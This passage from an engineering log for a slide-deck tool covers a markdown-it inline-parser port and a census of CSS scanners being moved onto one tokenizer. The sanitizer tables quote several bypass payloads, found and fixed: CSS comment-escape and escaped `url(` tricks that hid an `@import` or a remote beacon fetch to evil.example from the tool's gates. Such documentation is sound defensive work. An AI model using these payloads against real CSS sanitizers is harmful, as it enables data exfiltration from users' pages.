atoms (unclosed openers at the top and in containers, blocks closing across a break, a `$$` line under a paragraph,
inline `$`), each update compared with a parse from nothing on the tape and every range list, with more than 1,000
splices taken; and a memo the edit creates two slides above a single-line `$$ y $$`. Dropping the old-parse check
fails the walk; dropping the new-parse check fails the second test. An independent checker ran its own differential (math in lists and
quotes closing across a break, unclosed `$$` in containers, edits that change nesting, front matter, a BOM, CRLF): 176,000
updates over 11 seeds, 0 mismatches. It also confirmed the contract holds for math as installed: `math_block` has no
`alt`, so it never ends a paragraph, list or quote and is never tried silently.

## P4 landed: S2, the inline pass, and the token adapter (2026-11-16)

**What S2 is.** markdown-it 14.3.3's inline rules (`text`, `newline`, `escape`, `backticks`, `strikethrough`,
`emphasis`, `link`, `image`, `autolink`, `html_inline`, `entity`) and its post-processing (`balance_pairs`, the
strikethrough and emphasis passes), ported rule for rule onto a tape of inline records in
`docs/src/lib/segno-markdown/inline.ts`, as P2 ported the block rules. Lattice's one plugin inline rule, math's `$`,
runs unchanged through the plugin facade, tried only on its manifest's trigger. As with S1, the design's sketch (a
generated Segno tokenizer plus a hand driver) gave way to the port: D3's bar is markdown-it's tokens exactly, the
rules' languages are mostly not LL(1) (a code span's closer is a run of the opener's length; a link label nests by
skipping whole tokens), and porting makes the structure match by construction. The delimiter resolver states its
bound (G5) in its header and the README: linear in a leaf's delimiters, through `openersBottom` and `jumps`.

S2 runs per leaf and on first read (`inlineOf`), and keeps each leaf's tape with its slide's segment, so an update
re-reads only the edited slide's leaves; a change to the deck's reference labels drops the kept tapes, since a
reference link anywhere reads every definition. S1 now records the link reference definitions (label, destination
and title pieces, with their spelling) for it.

**One coordinate system.** A leaf's text is markdown-it's `content`, and `leafText` maps every character of it back to
the body: inside a quote or list item markdown-it drops each line's prefix, a table cell drops the `\` of an escaped
pipe, and a tab partly inside an indent becomes spaces (those map to the tab). The fuzz checks the map on every leaf
it builds. What it takes that a boundary reader does not need (where each container line's text starts, the content
columns of list markers, rules, fences and table rows, and the link reference definitions) is recorded only by a
DETAIL parse, through a recorder that lives in detail.ts: recording it on every parse cost the gallery's block pass
about a fifth, and carrying its code cost the home route's eager JavaScript 0.8 KB gzipped, which CI's route budget
caught. `slideDetail` parses one slide with detail on demand (a slide starts after a top-level break, where every
container is closed, so its text parsed alone has the same tokens), or the whole body once when most slides lack it;
`detailedModel` makes the first parse a detail parse. A leaf outside any container needs none.

**The token adapter.** `lib/core/model-tokens.mjs` builds markdown-it's tokens from the model, field for field (type,
tag, nesting, level, map, content, markup, info, attrs, children, block, hidden, meta) with `env.references`, reading
its configuration off the markdown-it instance it is given and refusing one it has no port of (`linkify`,
`typographer`, a missing rule). The strings markdown-it derives from a range come from markdown-it's own functions
(`normalizeLink`, `validateLink`, `normalizeLinkText`, `unescapeAll`, and a named entity's decoding), which is the one
thing it still borrows; P7 replaces them. `parseFromModel(md, src, env)` is `md.parse` with the block and inline
parsers swapped for the model and every other core rule running in its place. No render path calls it.

**Parity (§Acceptance, CommonMark).**

| Input | Files | Differences |
|---|---|---|
| every committed deck and fixture (`examples/`, galleries, baseline decks, exemplars, plugin and test fixtures) | 603 | 0 tokens (every field, children included, and `env.references`) |
| the same, rendered through the real engine with only the parse swapped (`model-parse-identity.test.js`) | 603, 7,669 model parses | 0 bytes |
| the bake-off corpus (decks and docs), through `parser:bakeoff:deck --inline` | 1,404 | 0 |
| a seeded fuzz over the inline rule surface, each document in eight leaf contexts | 600,000 in development (five seeds); 12,000 per unit run | 0 |
| CommonMark 0.31.2 spec examples, commonmark preset | 652 | 0 tokens; 652 render HTML identical to markdown-it's |

**Spec conformance, the metric D3 asked for:** 649 of 652 examples render the spec's HTML exactly, the same 649
markdown-it renders. The three that do not (218, 239, 240) are one difference, in markdown-it's renderer, not its
parse: an empty `<blockquote>` renders as `<blockquote></blockquote>` where the spec writes a newline inside it. The
spec's own test runner normalizes whitespace between tags and passes all three. (Run without replacing the spec's `→`
with a tab, as the npm package's extractor leaves it, twelve more examples look like failures; CommonMark's runner
replaces it, and so does the arm.) Reproduce: unpack `npm pack commonmark-spec@0.31.2` and run
`npm run parser:bakeoff:deck -- --inline --spec <dir>/package`.

The fuzz found two defects the corpus did not, both in this work and both fixed before it landed: a pooled inline
state handed plugin rules the same object across leaves, so math's per-parse memo leaked from one leaf into the next
(the facade keys it by that object; plugin rules now get a fresh view per parse, pinned by a test at both levels); and
a scanned leaf with no backtick closers left a table unset. Mutants of the resolver's rule-of-3 condition and of
`skipHtmlSpecial` turn the fuzz red; a table-alignment mutant in the adapter turns the engine identity red.

**A defect markdown-it and the engine had, fixed (HARD RULE #18).** Math's inline `$` rule searched to the end of the
paragraph for every `$` with no closer, so a paragraph of prices was quadratic: 100x the characters read for 10x the
input, in markdown-it and in the model alike. It now remembers, per parse and per `posMax`, that no closer lies ahead
(sound: whether a `$` closes depends only on its neighbors and on `posMax`). The first cut kept one slot, which every
link label holding a `$` overwrote (its `posMax` is the label's end), so `Costs $5 per seat, see [the $5 plan](u).`
repeated stayed quadratic: about 14x the time for 4x the input, 4.9 s at 131 KB in markdown-it. The maker-checker
review found it; the memo is a map keyed by `posMax`. Renders are unchanged; four shapes, that one included, hold the
ladder at 10x for 10x in `test/unit/core/model-tokens.test.js`. `html_inline` also matches a tag with a sticky regex at
its position instead of markdown-it's `src.slice(pos).match(/^…/)`, which copied the rest of the leaf at every `<`.

**The maker-checker review** (one `checker`; about 150,000 differential inputs of its own, every field compared,
plus 400,000 destinations against `validateLink(normalizeLink(…))` and an incremental fuzz of 19,000 decks with four
edits each) found no token difference, and four defects, all fixed here with a test that fails without the fix: the
one-slot math memo above; `modelTokens` ignored an `env.references` a caller had filled in (markdown-it resolves
against it, and its entries win over the document's; no engine path passes one, but `parseFromModel` claims to be
`md.parse`); an update through the package's CommonJS copy with a parser from its ESM copy wrote the line index into
the wrong copy's scratch (`updateDeckModel` now writes through `parser.lineScratch`); and a plugin inline rule whose
trigger is above ASCII was never tried.

**Bounds.** Seventeen hostile shapes in `inline.test.ts` (unmatched and rule-of-3 delimiter runs, strikethrough runs,
unclosed and nested labels, destinations, references and images, backtick runs of growing length, unclosed comments,
tags and autolinks, entities, escapes, breaks) each grow about 10x for 10x input, counted in characters read.

**Speed** (`npm run parser:bakeoff:deck -- --inline --runs 5` and `--model --runs 5`, 4-core Xeon 2.1 GHz, Node 22.23,
median and range):

| Measure | markdown-it | Deck model |
|---|---|---|
| S0-S1, gallery (59 KB), against markdown-it's block parse | 1.54 ms | **0.46 ms**, 3.19x (the owner's floor: 3x) |
| S0-S1, data-viz (12 KB) · card-tags (3 KB) | 0.46 · 0.12 ms | 0.16 · 0.04 ms, 2.89x · 3.05x (P2: 2.7x · 2.8x) |
| the inline parse alone, the gallery's 973 leaves | 2.2 ms | 0.43 ms, **5.2x** (range 4.2-5.3) |
| the inline parse alone, data-viz · card-tags | 1.0 · 0.04 ms | 7.9x · 2.3x |
| S0-S2 (every leaf read), gallery, against markdown-it's block + inline parse | 4.40 ms | **1.56 ms**, 2.79x (range 2.68-3.10) |
| S0-S2, data-viz · card-tags | 1.66 · 0.18 ms | 0.47 · 0.08 ms, **3.55x** · 2.08x |
| the corpus, S0-S2 throughput | 11.7 MB/s | 31.3 MB/s, 2.7x |
| a keystroke in the gallery's middle slide, the update and every leaf of that slide read again | the whole deck | **37 µs** |

The keystroke target (one slide, tens of microseconds) is met with S2 included, and S1 kept its 3x. **The S0-S2
target as written (under 1 ms on the gallery, against P0's 3.6 ms for markdown-it: about 3.6x) is met on data-viz
(3.55x) and not on the gallery (2.79x) or the 3 KB deck (2.08x, where per-parse fixed costs dominate).** The first cut
measured 2.0x on the gallery; what moved it, each re-measured:

- the detail S1 records (columns, container line starts, reference definitions) moved out of the lean parse into an
  on-demand detail parse and its recorder (detail.ts), shared from one whole-body parse when most slides lack it;
- the inline state pooled per nesting depth (one token buffer, no per-leaf arrays), levels kept at push and recomputed
  only when post-processing paired a delimiter;
- a leaf that is one slice of the body carries no run table; leaf lines are read off the slide's own segment, not
  searched for;
- a per-slide reader (`inlineSlide`) that looks the slide up once instead of once per leaf;
- the segment split walks a detail parse's side records once (it scanned them all per slide).

**What the gallery's 1.56 ms is**, measured part by part (interleaved, medians): the detail S1 with the model around it
about 0.6 ms, the inline parse about 0.5 ms, and the leaf texts and kept tapes about 0.4 ms. S1 and the inline parse
alone bound the ratio near 4.4x even if leaves cost nothing; reaching 3.6x would need the leaf bookkeeping near zero
while keeping each leaf's map to the body and the per-slide memo the keystroke path depends on. As with S1, the target
was an absolute time set on another machine.

**Restated by the owner on 2026-11-16 (#3256).** The targets are now ratios against markdown-it on the same machine,
one per stage: the block pass (S1) at least 3x markdown-it's block parse, met at 3.19x; the inline parse alone at
least 4x markdown-it's inline parse, met at 5.2x. S0-S2 stays a tracked metric that the bench reports for the gallery,
data-viz and card-tags (2.79x, 3.55x and 2.08x today), so a regression shows. §Speed targets carries the new rows.

**What P4 moves, and what it does not.** No reader is switched in this phase: the Studio's outline still tokenizes
heading sections with the boundary parser (`headingSplitPoints`), and Compose and CodeMirror still parse with their own
markdown-it and Lezer grammar. Those are P4b. The render path is P7, held to the identity test above and to the
adversarial trio before it switches.

## P5 census (2026-11-17)

P5 replaces every hand-written CSS scan in `lib/` with readers on ONE tokenizer (§Plan). This is the list of what it
replaces, the order, and what was decided before any reader moved.

**How it was found.** Three passes over committed source, vendor and generated files left out:
- CSS syntax inside regex literals: `url(`, `@import`, `@font-face`, `/*`, `var(--`, `</style`;
- declaration and block shapes: `[^;}]`, `{[^}]*}`, custom properties, `!important`, a brace `indexOf`;
- character loops that test for `{`, `}` or `/*` (the pass the first two missed: it found `leading-is.js`, `layout/ai.js`
  and `packages/plugin-css.mjs`).

Each hit was read by hand and kept only if it reads CSS syntax. "Callers" counts the modules that import the file.
**#22** means the scan decides what CSS may reach a document, or what a sanitizer removes (HARD RULE #22,
2026-08-17-theme-css-is-a-preview-sink.md §5, §9). **Bytes** means a change in the scan can change an exported or
rendered byte, so `npm run identity:check -- --strict` holds it.

**The tokenizer** is lib/core/css-tokens.js: `eachCssToken(css, visit, from, to)` and `cssTokens(css, from, to)`, one
API for a whole sheet and for an island (a stretch of a host text, offsets in the host's coordinates). Its grammar is
the `sheet` entry of `cssSpec` in lib/core/css-ref-grammar.js, whose `top` entry is the reader behind `cssRefSpans`
(#2871); the two share the escape, string and `url(` rules. It stays LL(1) but for the one bounded `url(` attempt `top`
already has.

**It is CommonJS, not an ES module (2026-11-23).** It shipped first as `css-tokens.mjs`, and the merge queue's Node 24
leg ejected #3294: about ten CommonJS readers require it and six ES modules import it, and Node 24 refuses to require
an ES module that an import is still loading (ERR_REQUIRE_ESM_RACE_CONDITION). Importing any of the six and then
requiring lib/engine before the import settled threw, on all six; main did not, because its parser was CommonJS
(`css-ref.generated.js`). A CommonJS module loads synchronously on both paths, so neither can race the other.
test/unit/core/css-tokens-load-race.test.js holds every importer on that order and pins the file as CommonJS. The same
race exists on main through lib/core/front-matter-fence.mjs:
followups.d/3294-p3-node24-require-esm-race.md.

**The package is the source; lib/core reads a copy (owner, 2026-11-30, #3596 D3 C).** P5a′ moves the tokenizer, its
parser and its grammar into `@laticent/segno-languages/css` (docs/src/lib/segno-markdown/css/). The tokenizer has to stay
CommonJS in lib/ (above), and workspace libraries ship ES modules only (tools/lib/build-workspace-lib.js), so lib/ cannot
re-export the package without Node's `require(esm)`, the path that raced in #3294. The owner chose, over a re-export (A)
and a CommonJS build of the package (B): tools/build-segno-grammar.js writes lib/core/css-ref.generated.js and
lib/core/css-tokens.js as CommonJS copies of css/parser.generated.ts and css/tokens.ts, each the source with its types
stripped and its module lines rewritten, nothing else. test/unit/core/segno-languages-copies.test.js holds each copy
fresh and its code byte for byte the source's, and `segno-lib:check` (in build:check) fails on a stale one. Measured
minified and gzipped: the lib/core pair is 5,097 B (5,098 B before the move); the package entry is 5,070 B; one bundle
that loads both is 7,621 B against 5,354 B for the copy alone, so a page that carries both pays about 2.3 KB. P2
pays none of it: the runtime and the Studio already carry the lib/core copy, so each hands it in rather than either
reader importing the package (next paragraph).

**P2: Calco and the Mermaid stand-in take the reader from their host (2026-11-30).** Neither may import lib/core, and
importing the package would put a second copy in every export runtime and in the Studio. So the host hands in the copy it
already carries. The runtime passes `lib/core/css-tokens.js` to every draw stand-in as `createShim(host, doc, css)`.
Calco ships into the page as `fn.toString()` source, so its host installs the reader as a page global, `CSS_READER` in
lib/core/office-export-policy.js, beside `PICTURE_WRITER`, and names it (`readSlide`'s `css`, `isContinuousTone`'s
second argument). The Studio installs the copy it loads; the CLI evaluates lib/export/css-reader-page.generated.js,
which build-segno-grammar writes from the two copies, through the debugging protocol, so a page's CSP does not apply.
A slide that needs a CSS read with no reader named throws. Measured: `npm run identity:check -- --strict` 510 decks, 0
differ; the editable PowerPoint export of the 123-slide layout gallery is byte-identical in light and dark but for
`docProps/core.xml`'s timestamp. One reading did change: a mask whose SVG holds double quotes (a computed value writes them
`\"`) now lifts as a path where it stayed a picture; test/integration/export/calco-pseudo.test.js holds it, and the
engine's own masks hold none.

**One parser, not two (coordinator, 2026-11-17).** Minified and gzipped, the `top` parser alone was 2,585 B, a separate
`sheet` parser 2,840 B, and one parser with both entries 3,073 B. The Studio already loads the `top` parser through
remote-ref.js, so two parsers would have cost it about 2.8 KB and one costs about 0.5 KB. So lib/core/css-ref.generated.js
holds the one parser with both entries, lib/core/css-tokens.js re-exports it as `cssParser`, and remote-ref.js keeps
handing `css-ref.generated.js` to `makeCssRefSpans`. No reading logic changed. The evidence:
- every function `top` runs (`r_wsUnit`, `r_hexEscape`, `r_escape`, `r_stringDq`, `r_stringSq`, `r_top`, `r_token`,
  `r_urlBody`), `parse` and every other top-level name of the old file are byte-identical in the new one but
  two: `KINDS` (seven kinds appended, the old ones keep their numbers) and `RULES` (a superset);
- `makeCssRefSpans` over the deleted parser and over `cssParser`, with no options and with `imageSet`, `urlArg` and
  `decls`, on the 209 stylesheets in the repo and 100,000 seeded inputs: 200,418 comparisons, 0 differ;
- test/unit/core/css-ref-spans-differential.test.js (the frozen legacy tokenizer) passes on the new source. test/unit/core/css-tokens.test.js holds it to css-tree's spec tokenizer
on 4,000 seeded inputs, token for token; the file's header lists the three places css-tree itself departs from the
spec and from Chromium, and the three places this tokenizer departs from it on purpose.

**The parser is a leaf of its own, not a region of the tokenizer (2026-11-24).** For a week the parser was generated
into a region of css-tokens.js, and remote-ref.js took it from there. That cost nothing while the tokenizer was an ES
module, because Rollup dropped the exports remote-ref.js did not read. Once the tokenizer became CommonJS (above),
Rollup could no longer drop any of `module.exports`, so every docs page that loads remote-ref.js eagerly carried the
whole tokenizer. The merge queue's docs build ejected #3294 a second time on it: home eagerJsGz at 320.9 KB against a
320.5 KB ceiling. Measured minified and gzipped, the parser alone (main's leaf) is 2,924 B, the parser taken from the ES
module tokenizer 3,193 B, and from the CommonJS one 5,417 B. So the generator writes the parser to
lib/core/css-ref.generated.js again, remote-ref.js requires that leaf as it did on main, and css-tokens.js requires it
too. The docs dev shim (docs/src/plugins/vite-cjs-lib-dev.mjs) inlines one level of sibling leaves, so both requires
load in the dev server; a third level would not. The same queue run caught
test/integration/export/read-slide-svg-text.test.js loading read-slide.mjs as a raw browser module, which cannot import
a CommonJS file; it now injects an esbuild bundle of the reader, the way the CLI ships the writer. The render tier runs
only in the merge queue, so PR CI could not see either.

**The naive comment strip is a measured bypass.** `/\/\*[\s\S]*?\*\//g` treats comments and strings as separate
layers, so a `/*` inside a string pairs with the next real `*/` and deletes everything between. Two measurements:
- css-scan.js's header: `gateCss` returned zero findings for a remote `@import` and a remote `url()` placed after
  `content: "/*"` (fixed when css-scan moved to lib/core/css-comments.mjs).
- Measured 2026-11-17 on `main` dbc4d73a, lib/export/cli-deck-sheet.js `rootsOnBase`: a palette
  `section::after{content:"/*"}` `@import 'indaco';` `/* note */` reads as importing no theme, so `cliThemeStore`
  prepends a second `@import 'lattice';` to a palette whose parent already brings it.

It is in 9 places in `lib/` (author-css.js, cli-deck-sheet.js, player-core.mjs ×4, slide-camera.mjs's `CSS_OPAQUE`
variant, surfaces.js, component.contract.js); each P5 PR removes every copy in the files it touches. `tools/` and
`test/` hold about 140 more, on theme and component CSS the repo itself writes; they are outside P5, which replaces the
readers that ship.

### Family A: decide what CSS is allowed (#22). P5c, with a checker and the browser oracles

| File: symbol | Reads | Callers | #22 | Bytes |
|---|---|---|---|---|
| core/css-scan.js: `findCssExfil`, `findCssImports`, `IMPORT_URL_RE` (**kept, reviewed in P5c:** its rule patterns run on the comment mask, which reads the tokenizer since #3729, and its address reads are the css-ref grammar; the #3729 differentials hold it to the tokenizer and to Chromium, WebKit and Gecko. PR 2 fixed `urlIsLocal`, which stripped quotes from an unquoted url's decoded value and from an `image-set()` string's contents, and trimmed every Unicode space where the URL parser trims only C0 controls and space (`url("\a0 data:/../collect")` fetched `/collect` in Chromium); a url inside `[...]` is skipped, and Chromium fetched none of 600 such sheets) | every off-device or script-bearing construct; each `@import` and its target | 3 (both gates, theme-core build) | yes | no |
| core/css-comments.mjs: `eachCssRun`, `stripCssComments`, `maskCssComments` (**moved in P5c:** the runs are the tokenizer's comment, string and url tokens. The hand-written walk opened a comment at `\/*`, an escaped `/`, and masked the rest of the sheet, so `.x\/*{} section{background:url(https://evil.example/leak.png)}` passed `gateCss` and Chromium fetched the beacon; it also missed an escaped `u\72l(` url token. Every shipped sheet masks the same; test/unit/core/css-comments-differential.test.js holds the gates to the tokenizer, with the old walk, frozen in tools/segno-legacy/css-comments.mjs, as the failing arm. The mask reads each character about 3 times where the walk read it once: linear, and the engine bench showed no render change. The red team found the tokenizer read `\` + newline as an escape inside a name, which CSS does not (§4.3.8): `\<newline>url(` became one function token whose `/*` hid a later remote `url()`, where the old walk had read it right. The grammar's `escape` rule now refuses a newline, in the package and every copy. Its re-check found two more departures the grammar had called the safe side: a digit run stood apart from its unit, and a name ended at a non-ASCII character, so `1url(#")` and `éurl(#")` were phantom on-device urls whose leftover quote hid a later remote one from gateCss and the diagram sanitizer (Chromium fetched it). Both now read as CSS does: `1url` is a dimension, `éurl(` a function. The digit run takes no `.` without a digit after it, so `1.url(` keeps its url (the red team's third pass). The card grader then found two more at the base, in the same grammar: `top` read `#` as text, so `#url(#")` was a phantom url, and no rule read the CDO `<!--`, so `--url(` became a function whose `/*` hid the rest. `top` now reads a hash, both rule sets read the CDO, and `<` ends a run so the CDO is found mid-value. The independent checker then showed the root of the class: a plain `url(#")")` is a bad url and a string to the spec, yet Chromium 158 kept the next rule live and fetched it. Rather than model Chromium, the gates (through the mask's one tokenizer pass) and the diagram sanitizer refuse any bad url whose target reads as on-device; the tokenizer package gained `cssBadUrls` and `isBadUrlToken`. The inversion lens found the strip, now about 40 ms on the base sheet, ran on every Studio render with a re-registered theme; `composeCss` keeps the last stripped base) | the canonical comment walk (strings and unquoted `url(` aware); feeds css-scan, the theme chain and themes.js | 9 | yes (through css-scan) | yes |
| theme/gate.js: `ENGINE_THEME_IMPORT_RE` (**kept, reviewed in P5c PR 2:** an allowlist; the engine now resolves only real `@import` rules, a subset of what it allows) | a theme's `@import 'name'` allowlist | 8 | yes | no |
| layout/gate.js (`gateCss`) (**moved in P5c PR 2:** `eachRule` reads the tokenizer's tokens and matches `{`, `(` and `[` blocks as CSS does. The hand-written walk counted braces, so an escaped `\{` or a `}` inside `(` hid a rule's end and `section.x .a{--q:\{} section{visibility:hidden}` passed while Chromium applied it to every slide: 315 of 3,000 accepted sheets escaped their class in the P5c scope oracle, 0 of 6,000 after. The trio then found four more axes, each applied to other slides in Chromium: an at-rule was named by splitting its head, so `@layer`, `@container`, `@media(…)` and an escaped `@media` hid an unscoped rule (every rule-holding at-rule is now entered by its token name, any other at-rule with a block fails closed); a style rule's body was never read, so a nested `& ~ section` or `:root:has(&) section` passed (each nested rule is now checked as the selectors it resolves to against its parent, as text, so `section.x .a { & + .b }` passes; a nested `@scope`'s roots resolve the same way and must carry the class, since `@scope (~ section)` rooted itself on other slides; the selector mask reads an escape as a name character, since `.q\"` opened a fake string that hid an `&`); `partScoped` asked only whether `.x` appeared, so `section:not(.x)` and `section.x ~ section` passed (the class must sit outside every `(…)` but a fully scoped `:is()`/`:where()`, with no sibling combinator after it); and `@property --color-text` re-registered a house token (a `@keyframes`, `@counter-style` or `@font-face` name must carry the component prefix outside the house namespaces; a dashed registration and `@page` fail closed, since a component named `fs` would own `--fs-body`). `@scope (section.x)` is read as scoped, since the scope fixer's `section.x :scope` matched nothing. The round-4 oracle, nested rules under deeper parents, nested `@scope` with `&` and combinator roots, escaped quotes, `--` heads, at-rules and `:is`/`:where` arms, accepted 3,488 of 6,000 sheets over two seeds and Chromium applied none to another slide. The line lookups moved to `lineIndexer` (16,000 rules took 8.3 s, quadratic, and now 0.2 s), a selector past 32 levels of `(` fails closed (`:is(` × 20,000 took 27 s), and a sheet whose nested selectors multiply past 500,000 characters of checking fails closed (64 wide parents × 3,000 children took 20 s, 412 ms now); test/unit/layout/gate-rule-walk.test.js) | component CSS scoping and refusals, through css-scan | 8 | yes | no |
| layout/ai.js: `nextOpen` and the block walk (**kept, reviewed in P5c PR 2:** a fixer, not a boundary; the Studio gates its output with `gateCss`) | whether a generated component's CSS stays scoped to its class | 2 | yes | no |
| packages/plugin-css.mjs: `scan`, `scopeSheet` (**kept, reviewed in P5c PR 2:** the sheet is rebuilt from what it parsed; 6,000 rebuilt sheets with hostile declarations stayed scoped in Chromium's CSSOM, and `findCssExfil` gates the original) | a plugin's `styles.css`, parsed and rebuilt under the plugin's root | 2 | yes | yes |
| core/sanitize-diagram-svg.mjs: `countImports`, the `@import` strip (**kept, reviewed in P5c, and fixed:** the strip refuses more than a token read (it cuts an `@import` inside a string and drops a sheet with an escaped one). It cut each `@import` once, and the cut joined the text around it into a new rule: `@im@import x;port url(…);` came out live, and Chromium fetched it. It now strips to a fixed point and drops the sheet if an `@import` still reads with escapes decoded. test/unit/core/diagram-style-text-differential.test.js holds it to the tokenizer: no `@import` survives. The red team then showed a remote `url()` passed untouched and fetched from a label; a sheet that names a target off the device (not `#id` or `data:`), or uses a function that fetches a string, is now dropped whole. Mermaid's own sheets name none, 12 diagram types in 4 themes) | `@import` in a diagram's `<style>`, before `sanitizeStyleText` | 2 | yes | yes (diagram SVG) |
| core/decl-value-safe.js (**kept, reviewed in P5c:** an anchored refusal, and a token read would accept more. Held to the tokenizer by test/unit/core/slide-value-readers-differential.test.js: no value it passes leaves its declaration. That test found an open `[` block it let through, which dropped the engine's later declarations in Chromium; it now balances `[` as well as `(`) | an author's declaration value; `url()` forms allowlisted | 2 | yes | yes |
| core/web-ref-readers.js: `MERMAID_FORBIDDEN` (**kept, reviewed in P5c:** a refusal list over the whole Mermaid source, wider than any CSS read; every remote target is read by the CSS grammar beside it. A CSS escape spelled a construct past it (`u\72l(x.png)` fetched a local file), so the list now also reads the text with its escapes decoded, through the injected `cssEscape`; test/unit/core/gallery-remote-refs.test.js) | `@import` in Mermaid CSS | 2 | yes | no |
| core/remote-ref.js: `cssRefSpans`, the `@import` probe | off-device refs in CSS (already on the css-ref grammar, #2871) | 21 | yes | no |
| engine/css.js: `URL_IMPORT_RE`, `THEME_IMPORT_RE` (**moved in P5c PR 2:** each pattern keeps its span, byte for byte, but a match counts only where the tokenizer reads an `@import` rule (lib/engine/real-imports.js): `@import 'lattice'` inside a string inlined the whole base there. Identity 519/0; test/unit/engine/real-imports.test.js) | a remote or quoted `@import` in author or theme CSS | 7 | yes | yes |
| engine/themes.js: `THEME_NAME_IMPORT_RE` (**moved in P5c PR 2**, with css.js: `content:"@import 'onyx';"`, `\@import 'onyx'` and an `@import` inside a url each spliced a registered palette; now only a real rule does) | which theme-name `@import` resolves against the registry; css.js's `THEME_IMPORT_RE` must agree with it and theme/gate.js allows a pinned subset of it (theme-gate.test.js), so it moves with those two | 2 | yes (through the agreement) | yes |
| packages/import-gate.js (**kept, reviewed in P5c PR 2:** it refuses css-scan's rule ids and reads no CSS of its own) | the package gate's refusing rules (css-scan's rule ids) | 7 | yes | no |
| core/url-scheme.js: the `url()` matcher (**kept, reviewed in P5c:** a token read would accept more, a `url(` inside a string. Alone it misses a `url(` left open at the end of the value, which CSS closes; every caller pairs it with decl-value-safe, which refuses that, and the pair fails closed against the tokenizer, test/unit/core/slide-value-readers-differential.test.js) | the scheme of each `url()` in a slide's CSS | 6 | yes | yes |
| core/door-attr.mjs: `cssRefTargets` (**kept, reviewed in P5c PR 2:** it reads the css-ref grammar; a bad url hides later targets from it, but Chromium drops the whole style attribute value after one and fetched nothing) | every address a CSS value holds, for the code door | 2 | yes | no |
| docs/src: anima/schema.ts `COLOR_FORBID`, vetrina/theme.ts `SINK_FN` (**reviewed in P5c PR 2:** anima's check is an anchored `var(--token)` allowlist, kept. Vetrina's ban missed `image-set(` and any escaped spelling, and both fetched through a `var()` in Chromium; it now names every fetching function and refuses a backslash, and its values reach the page only through `style.setProperty`, so none can add a declaration or a rule) | refuse a color value that holds `url(`, `image(`, `expression(` or a structural character | 1 each | yes | no |
| core/css-url.js: `firstCssUrl` (**kept, reviewed in P5c PR 2:** it reads a picture address for the transformers, which hand it to the image pipeline; not a gate) | the first `url()` target in a CSS text (transformers and the browser runtime) | 6 | no | yes (runtime, exports) |

### Family B: export and print assets. P5b, every byte held to identity:check

| File: symbol | Reads | Callers | #22 | Bytes |
|---|---|---|---|---|
| export/player-core.mjs: the comment, string and `url()` mask (×2), `noComments`, the `@font-face` walk, the `url()` list | minifying, `url()` rewriting and the font faces of the player's CSS | 3 | no | yes |
| export/player-prune.js: `@font-face` blocks (×3) (**moved in P5b:** onto lib/export/css-at-rules.js; six player exports byte-identical, test/unit/export/player-prune-fonts-differential.test.js) | the font faces the player keeps | 5 | no | yes |
| export/player-fonts.js: `FACE`, `DATA_URI` (**moved in P5b:** onto lib/export/css-at-rules.js, the one face reader the font code shares; six player exports byte-identical, test/unit/export/player-fonts-differential.test.js) | the embedded woff2 faces | 3 | no | yes |
| export/player-assets.mjs, player-images.mjs: data-URL `url()` | inlined data URLs | 1, 2 | no | yes |
| export/katex-inline.js: `woff2Src`, the `@font-face` split (**moved in P5b:** `woff2Srcs` and `faceRules` read tokens; byte-identical on KaTeX's sheet, test/unit/export/katex-inline-differential.test.js) | KaTeX's font faces | 3 | no | yes |
| export/marp-bundle.js: `FONT_URL`, the emoji `@font-face` drop (**moved in P5b:** `fontAssetsFor` reads `cssUrls`, `withoutEmojiFont` reads lib/export/css-at-rules.js; both answer the same on dist/lattice.css, test/unit/export/marp-bundle-fonts-differential.test.js) | font paths; one face removed | 6 | no | yes (Marp export) |
| export/marp-vscode-stub.js (**moved in P5b:** `stubOf` reads `cssTokens` and `cssImports`; every shipped sheet stubs the same, test/unit/export/marp-vscode-stub-differential.test.js), marp-bundle-math.js `STYLE_VALUE` (**kept, reviewed in P5b:** an anchored allowlist, not a reader; it refuses quotes, backslashes and `url(`, so its `;` split is exact on every value it accepts, and a token rewrite would move a #22 allowlist for no accuracy) | theme imports; a math style value | 3, 2 | no | yes |
| export/pdf-asset-reader.js (**moved in P5b:** `fontFaceBlocks` reads lib/export/css-at-rules.js; every shipped sheet reads the same, test/unit/export/pdf-font-faces-differential.test.js) | a local sheet's `@font-face` blocks | 2 | no | yes (PDF) |
| export/cli-deck-sheet.js: `THEME_IMPORT_RE`, the naive `COMMENT_RE` (**moved in P5b:** `importsTheme` reads `cssImports`; test/unit/export/cli-theme-import-differential.test.js) | whether a palette already imports a theme (the measured bypass above) | 2 | no | yes |
| export/author-css.js: the naive `COMMENT_RE`, the depth walk (**moved in P5b:** `stripCssComments` and `rootTokenCopy` read tokens; a comment between two tokens becomes one space, so `</`, a comment and `style>` never join into a closing tag; every shipped sheet and deck reads the same, test/unit/export/author-css-differential.test.js) | the author's CSS, re-wrapped (a #22 re-wrap site) | 3 | re-wrap | yes |
| export/inline-url-media.mjs, html-player.js `BACKGROUND_IMAGE_STRING`, deck-assets.js | web `url()` refs; file `url()`; `asset:` refs | 3, 4, 3 | no | yes |
| fonts/face-css.js: `AT_KEYWORD`, `HOP`, `URL_RE` | `@font-face` rules and their `src` URLs | 4 | no | yes |

**The speed-up (owner, #3596 D5: "Merge now, speed-up next").** Five Family B readers got slower on large text when they
moved: the two Marp readers on the 1.2 MB engine sheet and the three player readers on the player's font block. Two
changes put the exports back:

- **The Marp sheet is worked out once, at build** (tools/build-marp-sheet.js, lib/export/marp-bundle.js `MARP_SHEET`).
  The engine sheet is a build output, so `marpScopableCss(withoutEmojiFont(…))` and its `fontAssetsFor` list are too:
  `npm run build` writes `dist/lattice-marp-min.css` and `dist/lattice-marp-min.json` (the font list, and the byte count
  and SHA-256 of both sheets). The CLI (tools/export-marp.js `marpSheet`) and the Studio (deck-export.js `marpSheetFor`)
  copy the pair when both fingerprints match (the CLI also checks a fingerprint of the lib/ code that prepared it, so an
  edit there takes effect without a rebuild; the Studio uses the pair only in a production build) and work it out live
  when not, so the bundle never depends on whether the
  pair was built. A Marp export of `examples/portrait-roadmap.md` (whole process, median of 15, interleaved, one machine):
  about 350 ms before #3596, 487 to 526 ms after it, about 290 ms now. The bundle is byte-identical to the one #3596 wrote.
- **`cssAtRuleBlocks` streams and remembers** (lib/export/css-at-rules.js). It reads the tokenizer's stream instead of a
  token list (58 to 40 ms on the 3 MB sheet) and keeps the last sheet it read, so the player's three font readers share
  one pass over the same block. In a `--player` export of the same deck it spends 48 to 53 ms, against 68 to 83 ms after
  #3596; the player HTML is byte-identical.

The tokenizer's own pace (about 120 MB/s for the grammar, 3 MB in 26 ms) is the floor left; a faster grammar is the
lever for the large-text readers still waiting (face-css, player-core, player-assets, player-images).

